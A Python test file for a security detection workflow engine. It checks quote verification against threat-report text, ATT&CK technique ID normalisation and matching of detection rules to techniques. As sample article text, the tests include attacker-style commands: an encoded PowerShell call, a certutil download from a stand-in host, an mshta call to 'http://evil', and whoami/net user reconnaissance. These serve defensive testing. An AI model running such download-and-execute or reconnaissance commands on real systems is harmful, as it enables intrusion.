from workflow_engine.attack import AttackCatalog
from workflow_engine.builtin_tools import (
    CatalogCandidatesInput, CheckTechniquesInput, VerifyQuotesInput, catalog_candidates_with, check_techniques_with,
    verify_quotes,
)
from workflow_engine.catalog import CatalogEntry, InMemoryCatalog
from workflow_engine.registry import ToolContext

CONTEXT = ToolContext(run_id=1, step_id="s")
ARTICLE = "The actor ran   powershell.exe -enc SQBFAFgA\nthen used certutil -urlcache -f http://x/a.exe a.exe 😀 and cmd /c dir < list"


def test_quotes_are_found_ignoring_case_and_whitespace_and_the_rest_are_counted():
    items = [
        {"quote": "POWERSHELL.EXE -enc  SQBFAFgA then", "n": 1},
        {"quote": "certutil -urlcache -f http://x/a.exe", "n": 2},
        {"quote": "mshta.exe http://evil", "n": 3},
        {"n": 4},
        {"quote": "dir &lt; list", "n": 5},  # the skill saw "<" escaped and copied it that way
    ]

    result = verify_quotes(VerifyQuotesInput(text=ARTICLE, items=items), CONTEXT)

    assert [item["n"] for item in result.verified] == [1, 2, 5]
    assert [item["n"] for item in result.unverified] == [3, 4]
    assert (result.unverified_count, result.total) == (2, 5)
    start, end = result.spans[1].start, result.spans[1].end
    assert ARTICLE.encode("utf-16-le")[start * 2:end * 2].decode("utf-16-le") == "certutil -urlcache -f http://x/a.exe"


def test_technique_ids_are_normalised_replaced_or_dropped_with_a_reason():
    attack = AttackCatalog(version="test", techniques={
        "T1059": {"name": "Command and Scripting Interpreter", "tactics": ["execution"], "status": "active"},
        "T1059.001": {"name": "PowerShell", "tactics": ["execution"], "status": "active"},
        "T1086": {"name": "PowerShell", "tactics": ["execution"], "status": "revoked", "replaced_by": "T1059.001"},
        "T1064": {"name": "Scripting", "tactics": ["execution"], "status": "deprecated"},
    })
    items = [{"techniques": ["t1059.001", "T1086"], "id": "a"}, {"techniques": ["T1064", "T9999", "TA0002", 7]}, {"x": 1}]

    result = check_techniques_with(attack)(CheckTechniquesInput(items=items), CONTEXT)

    assert [item.get("techniques") for item in result.items] == [["T1059.001"], [], []]
    assert result.items[0]["id"] == "a"
    assert result.changes == [
        "item 0: T1086 is revoked, replaced by T1059.001 (PowerShell)",
        "item 1: T1064 is deprecated, dropped",
        "item 1: T9999 is not an ATT&CK Enterprise technique, dropped",
        "item 1: TA0002 is not a technique id, dropped",
        "item 1: 7 is not a technique id, dropped",
    ]
    assert (result.dropped_count, result.replaced_count, result.attack_version) == (4, 1, "test")


def test_the_shipped_attack_data_knows_current_and_revoked_techniques():
    attack = AttackCatalog.load()

    assert attack.check("T1059.001").name == "PowerShell"
    assert attack.check("T1086").id == "T1059.001"
    assert attack.check("T9999").status == "unknown"
    # A chain: T1150 was replaced by T1547.011, which was itself replaced by T1647.
    assert (attack.check("T1150").status, attack.check("T1150").id) == ("active", "T1647")


def test_every_id_the_shipped_data_calls_active_really_is():
    attack = AttackCatalog.load()

    wrong = [(given, attack.check(given).id) for given in attack.techniques
             if attack.check(given).status == "active" and attack.techniques[attack.check(given).id]["status"] != "active"]

    assert wrong == []


def test_a_revocation_ending_in_a_deprecated_technique_is_dropped_and_says_so():
    attack = AttackCatalog(version="test", techniques={
        "T1001": {"name": "Old", "tactics": [], "status": "revoked", "replaced_by": "T1002"},
        "T1002": {"name": "Retired", "tactics": [], "status": "deprecated"},
    })

    result = check_techniques_with(attack)(CheckTechniquesInput(items=[{"techniques": ["T1001"]}, {"techniques": "T1002"}]), CONTEXT)

    assert result.changes == ["item 0: T1001 was replaced by T1002, which is deprecated, dropped",
                              "item 1: techniques is not a list ('T1002'), dropped"]


def entry(id: str, techniques: list[str], title: str = "rule", query: str = "DeviceProcessEvents") -> CatalogEntry:
    return CatalogEntry(id=id, title=title, attack={"techniques": techniques}, query_language="kql", query=query, severity="high")


def test_catalog_candidates_say_how_each_rule_relates_to_the_technique_asked():
    catalog = InMemoryCatalog([
        entry("DET-1", ["T1059.001"], "Encoded PowerShell"),
        entry("DET-2", ["T1059"], "Script interpreter spawned by Office"),
        entry("DET-3", ["T1218.010"], "Regsvr32 scriptlet"),
        entry("DET-4", ["T1105"], "Certutil download", "DeviceProcessEvents | where ProcessCommandLine has 'urlcache'"),
        entry("DET-5", ["T1059.003"], "Cmd spawning certutil"),
    ])
    candidates = catalog_candidates_with(catalog)

    by_sub = candidates(CatalogCandidatesInput(techniques=["T1059.001"]), CONTEXT).candidates
    by_parent = candidates(CatalogCandidatesInput(techniques=["t1059"]), CONTEXT).candidates
    by_text = candidates(CatalogCandidatesInput(techniques=["T1105"], text="certutil urlcache download", limit=5), CONTEXT).candidates

    assert [(c.id, c.relation, c.matched) for c in by_sub] == [("DET-1", "exact", "T1059.001"), ("DET-2", "parent_technique", "T1059")]
    assert [(c.id, c.relation, c.matched) for c in by_parent] == [
        ("DET-1", "sub_technique", "T1059.001"), ("DET-2", "exact", "T1059"), ("DET-5", "sub_technique", "T1059.003")]
    assert [(c.id, c.relation) for c in by_text] == [("DET-4", "exact"), ("DET-5", "text")]


def test_a_technique_limit_keeps_the_closest_matches_so_a_broad_technique_cannot_flood_the_next_step():
    catalog = InMemoryCatalog([entry(f"SUB-{n}", ["T1059.001"]) for n in range(70)] + [entry("PARENT", ["T1059"])])
    candidates = catalog_candidates_with(catalog)

    everything = candidates(CatalogCandidatesInput(techniques=["T1059"]), CONTEXT).candidates
    capped = candidates(CatalogCandidatesInput(techniques=["T1059"], technique_limit=40), CONTEXT).candidates

    assert len(everything) == 71
    assert len(capped) == 40
    assert capped[0].id == "PARENT"  # the exact match first, then sub-techniques in catalog order
    assert [c.id for c in capped[1:4]] == ["SUB-0", "SUB-1", "SUB-2"]


def test_quotes_copied_with_escaped_ampersands_and_text_that_really_contains_entities_are_both_found():
    text = "Ran cmd /c whoami && net user, then echoed 1 &lt; 2 from an HTML-escaped post."
    items = [{"quote": "whoami &amp;&amp; net user"}, {"quote": "echoed 1 &lt; 2"}]

    result = verify_quotes(VerifyQuotesInput(text=text, items=items), CONTEXT)

    assert result.unverified_count == 0


def test_text_search_ignores_trailing_punctuation_and_fills_its_limit_after_technique_matches():
    catalog = InMemoryCatalog([
        entry("A", ["T1218.011"], "Rundll32 loading a DLL", "rundll32 dll"),
        entry("B", [], "DLL side-loading", "dll image load"),
        entry("C", [], "Unsigned DLL from temp", "dll temp"),
    ])

    found = catalog_candidates_with(catalog)(
        CatalogCandidatesInput(techniques=["T1218.011"], text="loads a dll.", limit=2), CONTEXT).candidates

    assert [(c.id, c.relation) for c in found] == [("A", "exact"), ("B", "text"), ("C", "text")]


def test_with_attack_data_renumbered_techniques_still_find_rules_tagged_with_the_old_id():
    attack = AttackCatalog.load()  # T1562.001 was revoked; its successor is T1685
    catalog = InMemoryCatalog([entry("OLD", ["T1562.001"], "Defender disabled"), entry("NEW", ["T1685"], "Tool tampering")],
                              attack)
    candidates = catalog_candidates_with(catalog)

    asked_new = candidates(CatalogCandidatesInput(techniques=["T1685"]), CONTEXT).candidates
    asked_old = candidates(CatalogCandidatesInput(techniques=["T1562.001"]), CONTEXT).candidates

    assert [(c.id, c.relation, c.matched) for c in asked_new] == [("OLD", "exact", "T1562.001"), ("NEW", "exact", "T1685")]
    assert [(c.id, c.relation, c.asked) for c in asked_old] == [("OLD", "exact", "T1562.001"), ("NEW", "exact", "T1562.001")]
